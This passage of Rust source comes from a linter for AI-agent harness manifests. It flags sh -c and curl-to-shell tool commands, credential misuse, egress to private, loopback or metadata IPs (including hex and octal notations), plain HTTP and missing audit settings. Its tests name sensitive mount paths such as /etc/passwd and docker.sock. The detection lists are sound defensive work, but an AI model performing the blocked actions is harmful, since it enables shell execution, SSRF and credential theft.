        if *arg != "-exec" && *arg != "-execdir" {
            return None;
        }
        let start = index + 1;
        let end = args[start..]
            .iter()
            .position(|item| *item == ";" || *item == "+" || *item == r"\;")
            .map_or(args.len(), |offset| start + offset);
        (start < end).then_some(&args[start..end])
    })
}

/// Scan argv / shell text for `sh -c` style (extra E011).
/// FIX-005: Extended for python3 -c, node -e, ruby -e, perl -e, env bash,
/// xargs sh, find -exec sh, awk system, curl piping to shell.
pub(super) fn e011_shell_tokens(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::{CommandSpec, ToolSource};
    let mut out = Vec::new();
    for (i, tool) in input.manifest.tools.iter().enumerate() {
        let command = match &tool.source {
            ToolSource::Mcp { command } | ToolSource::Local { command } => command,
            ToolSource::Http { .. } => continue,
        };
        let (bad, reason) = match command {
            CommandSpec::Argv(argv) => {
                let mut parts = Vec::with_capacity(argv.args.len().saturating_add(1));
                parts.push(argv.program.as_str());
                parts.extend(argv.args.iter().map(Text::as_str));
                if argv_executes_code(&parts) {
                    (true, "シェルまたは任意コードの実行を含みます")
                } else {
                    (false, "")
                }
            }
            CommandSpec::Shell(text) => {
                let s = text.as_str();
                if s.contains("sh -c") || s.contains("bash -c") {
                    (true, "sh/bash -c を含みます")
                } else if has_curl_pipe_pattern(s) {
                    (true, "curl/wgetの出力をシェルにパイプしています")
                } else {
                    (false, "")
                }
            }
        };
        if bad {
            out.push(Diagnostic::new(
                RuleId::ShellCommand,
                FieldPath::root().field("tools").index(i).field("command"),
                format!(
                    "tool {} の command が{}。シェル経由の実行は禁止です。",
                    tool.name, reason
                ),
                "シェルを使わず、実行するプログラムと引数を配列で書いてください。",
            ));
        }
    }
    if let Some(hooks) = &input.manifest.hooks {
        for (label, commands) in [
            ("pre_tool_call", &hooks.pre_tool_call),
            ("post_tool_call", &hooks.post_tool_call),
        ] {
            for argv in commands {
                let mut parts = Vec::with_capacity(argv.args.len().saturating_add(1));
                parts.push(argv.program.as_str());
                parts.extend(argv.args.iter().map(Text::as_str));
                if argv_executes_code(&parts) || hook_path_escapes(argv.program.as_str()) {
                    out.push(Diagnostic::new(
                        RuleId::ShellCommand,
                        FieldPath::root().field("hooks").field(label),
                        format!("hook {label} の command が宣言の範囲を超える実行です。"),
                        "プロジェクト内のプログラムを配列で指定してください。",
                    ));
                }
            }
        }
    }
    out
}

fn hook_path_escapes(program: &str) -> bool {
    program.contains("..") || is_dangerous_mount(program)
}

// Silence unused import if Text pieces unused in some builds.
#[allow(dead_code)]
fn _text_has_env(text: &Text) -> bool {
    text.pieces().iter().any(|p| matches!(p, Piece::Env(_)))
}

/// Today's date for waiver expiry checks (UTC calendar date).
#[must_use]
pub fn today_utc() -> Date {
    let secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    let days = i32::try_from(secs / 86_400).unwrap_or(i32::MAX);
    civil_from_days(days)
}

/// Algorithm from Howard Hinnant's date algorithms (public domain).
/// Casts are bounded by the calendar arithmetic.
#[allow(
    clippy::cast_possible_truncation,
    clippy::cast_possible_wrap,
    clippy::cast_sign_loss
)]
fn civil_from_days(days: i32) -> Date {
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = u32::try_from(z - era * 146_097).unwrap_or(0);
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146_096) / 365;
    let y = i32::try_from(yoe).unwrap_or(0) + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = if m <= 2 { y + 1 } else { y };
    Date::from_ymd_unchecked(
        u16::try_from(y).unwrap_or(u16::MAX),
        u8::try_from(m).unwrap_or(1),
        u8::try_from(d).unwrap_or(1),
    )
}

/// FIX-011: E015 - Model credential passed to a tool.
pub(super) fn e015_model_credential_on_tool(input: Input<'_>) -> Vec<Diagnostic> {
    let Some(model_cred) = &input.manifest.model.credential else {
        return Vec::new();
    };

    let mut out = Vec::new();
    for (i, tool) in input.manifest.tools.iter().enumerate() {
        if tool.credentials.iter().any(|c| c == model_cred) {
            out.push(Diagnostic::new(
                RuleId::ModelCredentialOnTool,
                FieldPath::root()
                    .field("tools")
                    .index(i)
                    .field("credentials"),
                format!(
                    "tool {} が model の credential \"{}\" を使用しています。model用のcredentialをtoolに渡してはいけません。",
                    tool.name, model_cred
                ),
                "tool専用のcredentialを別途定義し、そちらを使用してください。",
            ));
        }
    }
    out
}

/// FIX-011: W009 - Unused or misused credentials.
/// - Credential declared but not used by model or any tool
/// - Tool with network:none using an external API credential
pub(super) fn w009_credential_warnings(input: Input<'_>) -> Vec<Diagnostic> {
    use std::collections::HashSet;

    let mut out = Vec::new();
    let m = input.manifest;

    // Collect all used credential names
    let mut used: HashSet<&str> = HashSet::new();
    if let Some(ref cred) = m.model.credential {
        used.insert(cred.as_str());
    }
    for tool in &m.tools {
        for cred in &tool.credentials {
            used.insert(cred.as_str());
        }
    }

    // Check for unused credentials
    for (i, cred) in m.credentials.iter().enumerate() {
        if !used.contains(cred.name.as_str()) {
            out.push(Diagnostic::new(
                RuleId::UnusedOrMisusedCredential,
                FieldPath::root()
                    .field("credentials")
                    .index(i)
                    .field("name"),
                format!(
                    "credential {} は宣言されていますが、modelやtoolで使用されていません。",
                    cred.name
                ),
                "不要なcredentialを削除するか、適切なtoolで使用してください。",
            ));
        }
    }

    // Check for network:none tool with external API credential
    for (i, tool) in m.tools.iter().enumerate() {
        if tool.permissions.network == NetworkAccess::NoNetwork && !tool.credentials.is_empty() {
            // Check if any credential looks like an external API credential
            for cred_name in &tool.credentials {
                if let Some((_, cred)) = input.references.credential(cred_name) {
                    // API credentials typically have scope patterns indicating external services
                    let scope_lower = cred.scope.0.to_ascii_lowercase();
                    let is_external_api = scope_lower.contains("api")
                        || scope_lower.contains("model")
                        || scope_lower.contains("slack")
                        || scope_lower.contains("github")
                        || scope_lower.contains("gmail");

                    if is_external_api {
                        out.push(Diagnostic::new(
                            RuleId::UnusedOrMisusedCredential,
                            FieldPath::root()
                                .field("tools")
                                .index(i)
                                .field("credentials"),
                            format!(
                                "tool {} は network:none ですが、外部APIのcredential \"{}\" を持っています。",
                                tool.name, cred.name
                            ),
                            "permissions.network を egress-declared にするか、credentialを削除してください。",
                        ));
                    }
                }
            }
        }
    }

    out
}

/// Lowercase and strip a trailing DNS root dot (`localhost.` → `localhost`).
fn normalize_host(host: &str) -> String {
    let trimmed = host.trim();
    let stripped = trimmed.trim_end_matches('.');
    let base = if stripped.is_empty() {
        trimmed
    } else {
        stripped
    };
    base.to_ascii_lowercase()
}

/// FIX-012: Check if a host string represents a private/loopback/metadata IP.
///
/// Hostnames are normalized first (case and trailing dot). Numeric forms that
/// browsers and libc accept as IPv4 — a single decimal, hex (`0x7f000001`),
/// or dotted octets with octal (`0177.0.0.1`) — are interpreted before the
/// range check. `100.100.100.200` is the Alibaba Cloud metadata address.
fn is_private_or_metadata_host(host: &str) -> bool {
    let host = normalize_host(host);
    if host == "localhost" || host == "metadata.google.internal" {
        return true;
    }
    if host == "::1" {
        return true;
    }
    parse_ipv4_notation(&host).is_some_and(ipv4_is_forbidden)
}

fn ipv4_is_forbidden(ip: std::net::Ipv4Addr) -> bool {
    let octets = ip.octets();
    octets[0] == 0
        || octets[0] == 127
        || octets[0] == 10
        || (octets[0] == 172 && (16..=31).contains(&octets[1]))
        || (octets[0] == 192 && octets[1] == 168)
        || (octets[0] == 169 && octets[1] == 254)
        || ip == std::net::Ipv4Addr::new(100, 100, 100, 200)
}

/// Parses dotted IPv4, including octal and hex octets, and a single integer
/// (decimal, `0x` hex, or leading-zero octal) in network order.
fn parse_ipv4_notation(host: &str) -> Option<std::net::Ipv4Addr> {
    if let Some(hex) = host.strip_prefix("0x").filter(|rest| {
        !rest.is_empty() && !rest.contains('.') && rest.chars().all(|c| c.is_ascii_hexdigit())
    }) {
        let value = u32::from_str_radix(hex, 16).ok()?;
        return Some(std::net::Ipv4Addr::from(value));
    }
    if !host.contains('.') && host.chars().all(|c| c.is_ascii_digit()) {
        let value = if host.len() > 1 && host.starts_with('0') {
            u32::from_str_radix(host, 8).ok()?
        } else {
            host.parse::<u32>().ok()?
        };
        return Some(std::net::Ipv4Addr::from(value));
    }
    let parts: Vec<&str> = host.split('.').collect();
    if parts.len() != 4 {
        return host.parse().ok();
    }
    let mut octets = [0_u8; 4];
    for (index, part) in parts.iter().enumerate() {
        octets[index] = parse_ipv4_octet(part)?;
    }
    Some(std::net::Ipv4Addr::from(octets))
}

fn parse_ipv4_octet(part: &str) -> Option<u8> {
    if let Some(hex) = part.strip_prefix("0x") {
        if hex.is_empty() || !hex.chars().all(|c| c.is_ascii_hexdigit()) {
            return None;
        }
        return u8::from_str_radix(hex, 16).ok();
    }
    if part.len() > 1 && part.starts_with('0') {
        if !part.bytes().all(|b| (b'0'..=b'7').contains(&b)) {
            return None;
        }
        return u8::from_str_radix(part, 8).ok();
    }
    part.parse().ok()
}

/// FIX-012: E016 - Egress to private/loopback/metadata IP.
pub(super) fn e016_private_ip_egress(input: Input<'_>) -> Vec<Diagnostic> {
    let mut out = Vec::new();

    for (i, egress) in input.manifest.runtime.network.egress.iter().enumerate() {
        let host = egress.host.text().as_str();
        if is_private_or_metadata_host(host) {
            out.push(Diagnostic::new(
                RuleId::PrivateIpEgress,
                FieldPath::root()
                    .field("runtime")
                    .field("network")
                    .field("egress")
                    .index(i)
                    .field("host"),
                format!(
                    "egress の host \"{host}\" はプライベート/ループバック/メタデータIPです。セキュリティリスクがあります。",
                ),
                "このegressが本当に必要な場合は、waiverを追加してください。",
            ));
        }
    }
    for (i, preset) in input.manifest.proxy_presets.iter().enumerate() {
        let host = preset.upstream.text().as_str();
        if is_private_or_metadata_host(host) {
            out.push(Diagnostic::new(
                RuleId::PrivateIpEgress,
                FieldPath::root()
                    .field("proxy_presets")
                    .index(i)
                    .field("upstream"),
                format!(
                    "proxy_presets の upstream \"{host}\" はプライベート/ループバック/メタデータIPです。セキュリティリスクがあります。",
                ),
                "公開ホスト名を upstream に書くか、このプリセットを削除してください。",
            ));
        }
    }

    out
}

/// E017: Gemini CLI rejects non-HTTPS base URLs except localhost.
pub(super) fn e017_gemini_preset(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::PresetName;
    let mut out = Vec::new();
    for (index, cred) in input.manifest.credentials.iter().enumerate() {
        if cred.preset != Some(PresetName::GeminiCli) {
            continue;
        }
        out.push(Diagnostic::new(
            RuleId::GeminiPresetUnsupported,
            credential_preset_path(index),
            format!(
                "credential {} の preset が gemini-cli です。Gemini CLI は HTTPS 必須で、localhost 以外の HTTP を拒否するため、内部の egress-proxy へは向けられません。",
                cred.name
            ),
            "inject: env にするか、preset を削除してください。内部HTTPへの向け替えは生成しません。",
        ));
    }
    out
}

/// E018: egress-proxy injection must name a usable preset backed by an env var.
pub(super) fn e018_egress_proxy_preset(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::PresetName;
    let mut out = Vec::new();
    let mut seen_placeholder = Vec::new();
    let mut seen_base_url = Vec::new();
    let mut seen_prefix = Vec::new();
    for (index, cred) in input.manifest.credentials.iter().enumerate() {
        if cred.inject != Inject::EgressProxy || cred.preset == Some(PresetName::GeminiCli) {
            continue;
        }
        let Some(preset) = &cred.preset else {
            out.push(Diagnostic::new(
                RuleId::EgressProxyPresetInvalid,
                credential_preset_path(index),
                format!(
                    "credential {} は inject: egress-proxy ですが preset がありません。ヘッダ形式の既定値はありません。",
                    cred.name
                ),
                "preset: claude-code のように組み込み名を書くか、proxy_presets で独自APIを宣言してください。向け替えできない鍵は inject: env です。",
            ));
            continue;
        };
        if let PresetName::Custom(name) = preset
            && !input
                .manifest
                .proxy_presets
                .iter()
                .any(|item| &item.name == name)
        {
            out.push(Diagnostic::new(
                RuleId::EgressProxyPresetInvalid,
                credential_preset_path(index),
                format!(
                    "credential {} の preset \"{name}\" は proxy_presets にありません。",
                    cred.name
                ),
                "proxy_presets に同じ name を書くか、preset を組み込み名にしてください。",
            ));
            continue;
        }
        if !matches!(cred.source, CredentialSource::Env { .. }) {
            out.push(Diagnostic::new(
                RuleId::EgressProxyPresetInvalid,
                FieldPath::root()
                    .field("credentials")
                    .index(index)
                    .field("source"),
                format!(
                    "credential {} を proxy に注入するには source: env が必要です。",
                    cred.name
                ),
                "source: env と env: 変数名を書いてください。file と vault-ref は注入値の取得元にしません。",
            ));
            continue;
        }
        if let Some(wiring) = inject_wiring(input.manifest, preset) {
            if seen_placeholder.contains(&wiring.placeholder_env) {
                out.push(Diagnostic::new(
                    RuleId::EgressProxyPresetInvalid,
                    credential_preset_path(index),
                    format!(
                        "placeholder の環境変数 {} が複数の注入先で使われています。",
                        wiring.placeholder_env
                    ),
                    "credential ごとに別の placeholder_env を使うか、注入は1つにしてください。",
                ));
            }
            seen_placeholder.push(wiring.placeholder_env);
            if let Some(base) = wiring.base_url_env {
                if seen_base_url.contains(&base) {
                    out.push(Diagnostic::new(
                        RuleId::EgressProxyPresetInvalid,
                        credential_preset_path(index),
                        format!("base URL の環境変数 {base} が複数の注入先で使われています。"),
                        "base_url_env が重ならないようにしてください。",
                    ));
                }
                seen_base_url.push(base);
            }
            if seen_prefix.contains(&wiring.path_prefix) {
                out.push(Diagnostic::new(
                    RuleId::EgressProxyPresetInvalid,
                    credential_preset_path(index),
                    format!(
                        "注入経路 {} が複数の credential で使われています。",
                        wiring.path_prefix
                    ),
                    "同じ preset の注入は1つの credential にしてください。",
                ));
            }
            seen_prefix.push(wiring.path_prefix);
        }
    }
    out
}

struct InjectWiring {
    placeholder_env: String,
    base_url_env: Option<String>,
    path_prefix: String,
}

fn inject_wiring(
    manifest: &crate::manifest::model::Manifest<Draft>,
    preset: &crate::manifest::model::PresetName,
) -> Option<InjectWiring> {
    use crate::manifest::model::PresetName;
    match preset {
        PresetName::ClaudeCode => Some(InjectWiring {
            placeholder_env: "ANTHROPIC_API_KEY".to_owned(),
            base_url_env: Some("ANTHROPIC_BASE_URL".to_owned()),
            path_prefix: "/anthropic".to_owned(),
        }),
        PresetName::Codex => Some(InjectWiring {
            placeholder_env: "OPENAI_API_KEY".to_owned(),
            base_url_env: None,
            path_prefix: "/openai".to_owned(),
        }),
        PresetName::GeminiCli => None,
        PresetName::Custom(name) => manifest
            .proxy_presets
            .iter()
            .find(|item| &item.name == name)
            .map(|item| InjectWiring {
                placeholder_env: item.placeholder_env.as_str().to_owned(),
                base_url_env: Some(item.base_url_env.as_str().to_owned()),
                path_prefix: item.path_prefix.clone(),
            }),
    }
}

fn credential_preset_path(index: usize) -> FieldPath {
    FieldPath::root()
        .field("credentials")
        .index(index)
        .field("preset")
}

/// E019: the generated compose must not publish the proxy on the host.
pub(super) fn e019_inject_port_published(input: Input<'_>) -> Vec<Diagnostic> {
    let arts = crate::generate::artifacts(
        input.manifest,
        "",
        crate::manifest::hash::ManifestHash::of(b""),
        Path::new("."),
    );
    if crate::generate::proxy_publishes_host_port(&arts.docker_compose) {
        vec![Diagnostic::new(
            RuleId::InjectPortPublished,
            FieldPath::root().field("runtime").field("network"),
            "生成した compose が egress-proxy のポートをホストへ公開しています。注入ポート 10001 は内部ネットワークだけです。",
            "egress-proxy から ports を削除してください。",
        )]
    } else {
        Vec::new()
    }
}

/// W020: Claude Code still dials api.anthropic.com for non-inference checks.
pub(super) fn w020_claude_direct_egress(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::PresetName;
    let allowed = input.manifest.runtime.network.egress.iter().any(|egress| {
        normalize_host(egress.host.text().as_str()) == "api.anthropic.com"
            && egress.port.get() == 443
    });
    if allowed {
        return Vec::new();
    }
    input
        .manifest
        .credentials
        .iter()
        .enumerate()
        .filter(|(_, cred)| cred.preset == Some(PresetName::ClaudeCode))
        .map(|(index, cred)| {
            Diagnostic::new(
                RuleId::ClaudeDirectEgressMissing,
                credential_preset_path(index),
                format!(
                    "credential {} は preset: claude-code ですが、egress に api.anthropic.com:443 がありません。推論以外の直接通信（fast mode や WebFetch）は CONNECT 許可が無いと失敗します。",
                    cred.name
                ),
                "egress に host: api.anthropic.com と port: 443 を追加してください。",
            )
        })
        .collect()
}

/// W021: the declaration has no observability block.
pub(super) fn w021_observability_missing(input: Input<'_>) -> Vec<Diagnostic> {
    if input.manifest.observability.is_some() {
        return Vec::new();
    }
    vec![Diagnostic::new(
        RuleId::ObservabilityMissing,
        FieldPath::root().field("observability"),
        "observability がありません。trace も監査記録も残りません。",
        "observability.traces.format: jsonl と observability.audit.sink: .harness/audit、include: [approvals, tool-calls, egress-denied] を宣言してください。",
    )]
}

/// W022: approvals are required, but the audit declaration does not record them.
pub(super) fn w022_approval_audit_missing(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::{ApprovalDefault, AuditInclude};
    if input.manifest.approvals.default == ApprovalDefault::Disabled {
        return Vec::new();
    }
    let records_approvals = input
        .manifest
        .observability
        .as_ref()
        .and_then(|obs| obs.audit.as_ref())
        .is_some_and(|audit| audit.include.contains(&AuditInclude::Approvals));
    if records_approvals {
        return Vec::new();
    }
    vec![Diagnostic::new(
        RuleId::ApprovalAuditMissing,
        FieldPath::root()
            .field("observability")
            .field("audit")
            .field("include"),
        "承認が有効ですが、observability.audit.include に approvals がありません。誰が何を承認したかが残りません。",
        "observability.audit.sink と include: [approvals] を宣言してください。",
    )]
}

/// W023: hostname CONNECT allows are resolved without Unbound.
pub(super) fn w023_connect_dns_unfiltered(input: Input<'_>) -> Vec<Diagnostic> {
    if input.manifest.runtime.network.dns_filter.enabled {
        return Vec::new();
    }
    let hostname = input.manifest.runtime.network.egress.iter().any(|egress| {
        egress
            .host
            .text()
            .as_str()
            .parse::<std::net::Ipv4Addr>()
            .is_err()
    });
    if !hostname {
        return Vec::new();
    }
    vec![Diagnostic::new(
        RuleId::ConnectDnsUnfiltered,
        FieldPath::root()
            .field("runtime")
            .field("network")
            .field("dns_filter"),
        "CONNECT 許可にホスト名がありますが、名前解決が Unbound の private-address を通りません。解決結果が loopback、private、link-local、メタデータ、CGNAT、multicast、broadcast でも接続できます。フィルタを入れても、許可名が攻撃者の公開 IP に解決される接続、proxy を経由しないリテラル IP への直接 TCP、503 と上流障害の区別は残ります。この警告は遮断の代わりではありません。",
        "runtime.network.dns_filter を省略するか enabled: true にしてください。ホスト名の CONNECT 許可をやめる場合は egress の host をリテラル IP だけにしてください。",
    )]
}

/// FIX-012: W010 - DNS resolution is open.
pub(super) fn w010_dns_open(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::Dns;

    if input.manifest.runtime.network.dns == Dns::Open {
        vec![Diagnostic::new(
            RuleId::DnsOpen,
            FieldPath::root()
                .field("runtime")
                .field("network")
                .field("dns"),
            "runtime.network.dns が open です。任意のホストを解決できるため、データ漏洩のリスクがあります。",
            "dns: restricted を使用して、egress で宣言されたホストのみ解決可能にしてください。",
        )]
    } else {
        Vec::new()
    }
}

/// FIX-015: W011 - Approvers empty when approval required.
pub(super) fn w011_approvers_empty(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::{Approval, ApprovalDefault};

    let m = input.manifest;
    // Check if any tool requires approval or default requires approval
    let approval_needed = m.approvals.default != ApprovalDefault::Disabled
        || m.tools.iter().any(|t| t.approval == Approval::Required);

    if approval_needed && m.approvals.approvers.is_empty() {
        vec![Diagnostic::new(
            RuleId::ApproversEmpty,
            FieldPath::root().field("approvals").field("approvers"),
            "承認が必要ですが approvals.approvers が空です。承認を処理する人がいません。",
            "approvals.approvers に承認者を追加してください（例: [\"team:platform\"]）。",
        )]
    } else {
        Vec::new()
    }
}

/// FIX-015: W012 - `per_day_usd` < `per_task_usd`.
pub(super) fn w012_daily_below_task(input: Input<'_>) -> Vec<Diagnostic> {
    let Some(limits) = &input.manifest.limits else {
        return Vec::new();
    };
    let Some(per_task) = limits.cost.per_task_usd else {
        return Vec::new();
    };
    let Some(per_day) = limits.cost.per_day_usd else {
        return Vec::new();
    };
    if per_day.get() < per_task.get() {
        vec![Diagnostic::new(
            RuleId::DailyLimitBelowTask,
            FieldPath::root()
                .field("limits")
                .field("cost")
                .field("per_day_usd"),
            format!(
                "per_day_usd ({}) が per_task_usd ({}) より小さいです。1タスクですら上限を超えます。",
                per_day.get(),
                per_task.get()
            ),
            "per_day_usd を per_task_usd 以上に設定してください。",
        )]
    } else {
        Vec::new()
    }
}

/// Memory above this is considered extreme (FIX-015).
const EXTREME_MEMORY_BYTES: u64 = 64 * 1024 * 1024 * 1024; // 64Gi
/// CPU above this many cores is considered extreme. `1000` is the reported case.
const EXTREME_CPU_MILLIS: u64 = 64 * 1000;

/// FIX-015: W013 - Extreme resources.
pub(super) fn w013_extreme_resources(input: Input<'_>) -> Vec<Diagnostic> {
    let mut out = Vec::new();
    let resources = &input.manifest.runtime.resources;

    // Check for extreme memory
    if resources.memory.bytes() > EXTREME_MEMORY_BYTES {
        out.push(Diagnostic::new(
            RuleId::ExtremeResources,
            FieldPath::root()
                .field("runtime")
                .field("resources")
                .field("memory"),
            format!(
                "memory が {} です。64Gi を超えており、極端に大きな値です。",
                resources.memory
            ),
            "本当に必要か確認し、必要であれば waiver を追加してください。",
        ));
    }
    if resources.cpu.millis() > EXTREME_CPU_MILLIS {
        out.push(Diagnostic::new(
            RuleId::ExtremeResources,
            FieldPath::root()
                .field("runtime")
                .field("resources")
                .field("cpu"),
            format!(
                "cpu が {} です。64 を超えており、極端に大きな値です。",
                resources.cpu
            ),
            "本当に必要か確認し、必要であれば waiver を追加してください。",
        ));
    }
    if input.manifest.approvals.timeout.seconds() == 0 {
        out.push(Diagnostic::new(
            RuleId::ExtremeResources,
            FieldPath::root().field("approvals").field("timeout"),
            "approvals.timeout が 0s です。承認が即時に失効します。",
            "24h のように、承認を待つのに足る長さにしてください。",
        ));
    }

    out
}

/// FIX-015: W014 - Timeout mismatch.
pub(super) fn w014_timeout_mismatch(input: Input<'_>) -> Vec<Diagnostic> {
    let Some(limits) = &input.manifest.limits else {
        return Vec::new();
    };
    let Some(per_task) = limits.time.per_task else {
        return Vec::new();
    };
    let timeout = input.manifest.runtime.resources.timeout;

    let timeout_secs = timeout.seconds();
    let per_task_secs = per_task.seconds();

    if timeout_secs == per_task_secs {
        Vec::new()
    } else {
        vec![Diagnostic::new(
            RuleId::TimeoutMismatch,
            FieldPath::root()
                .field("limits")
                .field("time")
                .field("per_task"),
            format!(
                "resources.timeout ({timeout}) と limits.time.per_task ({per_task}) が異なります。混乱を招く可能性があります。"
            ),
            format!("両方を同じ値（例: {timeout}）に揃えることを推奨します。"),
        )]
    }
}

/// W017: a tool command is not pinned by version or digest.
pub(super) fn w017_tool_identity_unpinned(input: Input<'_>) -> Vec<Diagnostic> {
    let mut out = Vec::new();
    for (index, tool) in input.manifest.tools.iter().enumerate() {
        if tool.version.is_some() || tool.digest.is_some() {
            continue;
        }
        out.push(Diagnostic::new(
            RuleId::ToolIdentityUnpinned,
            FieldPath::root().field("tools").index(index),
            format!(
                "tool {} に version も digest もありません。バイナリを差し替えても権限の差分には出ません。",
                tool.name
            ),
            "version: \"1.4.0\" または digest: sha256: と64桁の16進数を追加してください。",
        ));
    }
    out
}

/// W018: explicit `traces.format: none`.
pub(super) fn w018_traces_disabled(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::TraceFormat;
    let Some(obs) = &input.manifest.observability else {
        return Vec::new();
    };
    if obs.traces.format != TraceFormat::None {
        return Vec::new();
    }
    vec![Diagnostic::new(
        RuleId::TracesDisabled,
        FieldPath::root()
            .field("observability")
            .field("traces")
            .field("format"),
        "observability.traces.format が none です。実行時のtraceが残りません。",
        "format: otel または jsonl を検討してください。boundaryで none を禁止できます。",
    )]
}

/// W019: identity is absent.
pub(super) fn w019_identity_undeclared(input: Input<'_>) -> Vec<Diagnostic> {
    if input.manifest.identity.is_some() {
        return Vec::new();
    }
    vec![Diagnostic::new(
        RuleId::IdentityUndeclared,
        FieldPath::root().field("identity"),
        "identity がありません。誰の権限で動くかが宣言されていません。",
        "identity:\n  agent: agent:doc-summarizer\n  on_behalf_of: team:platform\nを追加してください。",
    )]
}

/// FIX-027: W015 - Duplicate egress hosts.
pub(super) fn w015_duplicate_egress(input: Input<'_>) -> Vec<Diagnostic> {
    use std::collections::HashMap;

    let mut host_counts: HashMap<&str, Vec<usize>> = HashMap::new();
    for (i, egress) in input.manifest.runtime.network.egress.iter().enumerate() {
        let host = egress.host.text().as_str();
        host_counts.entry(host).or_default().push(i);
    }

    let mut out = Vec::new();
    for (host, indices) in host_counts {
        if indices.len() > 1 {
            out.push(Diagnostic::new(
                RuleId::DuplicateEgress,
                FieldPath::root()
                    .field("runtime")
                    .field("network")
                    .field("egress")
                    .index(indices[1]),
                format!("egress のホスト \"{host}\" が複数回宣言されています（インデックス: {indices:?}）。"),
                "重複を削除してください。",
            ));
        }
    }
    out
}

/// Cost below this is considered extremely small (FIX-027).
const COST_WARN_LOW_USD: f64 = 0.01;

/// FIX-027: W016 - Cost limit too low.
pub(super) fn w016_cost_limit_too_low(input: Input<'_>) -> Vec<Diagnostic> {
    let Some(limits) = &input.manifest.limits else {
        return Vec::new();
    };
    let Some(usd) = limits.cost.per_task_usd else {
        return Vec::new();
    };
    if usd.get() > 0.0 && usd.get() < COST_WARN_LOW_USD {
        vec![Diagnostic::new(
            RuleId::CostLimitTooLow,
            FieldPath::root()
                .field("limits")
                .field("cost")
                .field("per_task_usd"),
            format!(
                "limits.cost.per_task_usd が {} で、{COST_WARN_LOW_USD} 未満です。正常な動作が困難な可能性があります。",
                usd.get()
            ),
            "意図した上限か確認してください。",
        )]
    } else {
        Vec::new()
    }
}

/// FIX-017: Check for plain HTTP (non-HTTPS) URLs.
fn is_plain_http(url: &str) -> bool {
    url.starts_with("http://")
}

/// FIX-017: W011 - Plain HTTP URL (no HTTPS) or port mismatch.
/// Note: We're using E004/warning for http as it's about destination security,
/// but we implement checks here and add to existing warnings.
pub(super) fn http_security_warnings(input: Input<'_>) -> Vec<Diagnostic> {
    use crate::manifest::model::ToolSource;
    let mut out = Vec::new();
    let m = input.manifest;

    // Check model endpoint
    if let Some(endpoint) = &m.model.endpoint {
        let url_str = endpoint.text().as_str();
        if is_plain_http(url_str) {
            out.push(Diagnostic::new(
                RuleId::UndeclaredEgress,
                FieldPath::root().field("model").field("endpoint"),
                format!(
                    "model.endpoint \"{url_str}\" が http:// を使用しています。HTTPSを使用してください。",
                ),
                "https:// を使用してください。",
            ));
        }
    }

    // Check tool URLs
    for (i, tool) in m.tools.iter().enumerate() {
        if let ToolSource::Http { url } = &tool.source {
            let url_str = url.text().as_str();
            if is_plain_http(url_str) {
                out.push(Diagnostic::new(
                    RuleId::UndeclaredEgress,
                    FieldPath::root().field("tools").index(i).field("url"),
                    format!(
                        "tool {} の url \"{}\" が http:// を使用しています。HTTPSを使用してください。",
                        tool.name, url_str
                    ),
                    "https:// を使用してください。",
                ));
            }

            // FIX-017: Check port matches egress declaration
            if let Some((host, port)) = extract_host_port(url_str) {
                let declared = m
                    .runtime
                    .network
                    .egress
                    .iter()
                    .any(|e| e.host.text().as_str() == host && e.port.get() == port);
                if !declared
                    && m.runtime
                        .network
                        .egress
                        .iter()
                        .any(|e| e.host.text().as_str() == host)
                {
                    // Host is declared but port doesn't match
                    out.push(Diagnostic::new(
                        RuleId::UndeclaredEgress,
                        FieldPath::root().field("tools").index(i).field("url"),
                        format!(
                            "tool {} の url のポート {port} が egress の宣言と一致しません。",
                            tool.name
                        ),
                        format!("runtime.network.egress に port: {port} を追加してください。"),
                    ));
                }
            }
        }
    }

    out
}

/// Extract host and port from URL.
fn extract_host_port(url: &str) -> Option<(String, u16)> {
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))?;
    let host_port = rest.split(['/', '?', '#']).next()?;

    if let Some((host, port_str)) = host_port.rsplit_once(':')
        && let Ok(port) = port_str.parse::<u16>()
    {
        return Some((host.to_owned(), port));
    }

    // Default ports
    let host = host_port.to_owned();
    let default_port = if url.starts_with("https://") { 443 } else { 80 };
    Some((host, default_port))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn is_dangerous_mount_detects_path_escape() {
        assert!(is_dangerous_mount("../secrets"));
        assert!(is_dangerous_mount("./data/../../secrets"));
        assert!(is_dangerous_mount("/home/user/../../etc/passwd"));
    }

    #[test]
    fn is_dangerous_mount_detects_etc() {
        assert!(is_dangerous_mount("/etc"));
        assert!(is_dangerous_mount("/etc/passwd"));
        assert!(is_dangerous_mount("/ETC"));
    }

    #[test]
    fn is_dangerous_mount_detects_docker_sock() {
        assert!(is_dangerous_mount("/var/run/docker.sock"));
        assert!(is_dangerous_mount("./docker.sock"));
    }

    #[test]
    fn is_dangerous_mount_detects_git_and_harness() {
        assert!(is_dangerous_mount(".git"));
        assert!(is_dangerous_mount(".git/config"));
        assert!(is_dangerous_mount("project/.git"));
        assert!(is_dangerous_mount(".harness"));
        assert!(is_dangerous_mount(".harness/config"));
    }

    #[test]
    fn is_dangerous_mount_allows_safe_paths() {
        assert!(!is_dangerous_mount("./workspace"));
        assert!(!is_dangerous_mount("./data"));
        assert!(!is_dangerous_mount("/opt/app"));
    }

    #[test]
    fn scope_too_broad_detects_new_patterns() {
        // FIX-016: root, owner, write-all, full, trailing :*
        assert!(scope_too_broad("root"));
        assert!(scope_too_broad("owner:all"));
        assert!(scope_too_broad("repo:write-all"));
        assert!(scope_too_broad("full"));
        assert!(scope_too_broad("full:control"));
        assert!(scope_too_broad("scope:full"));
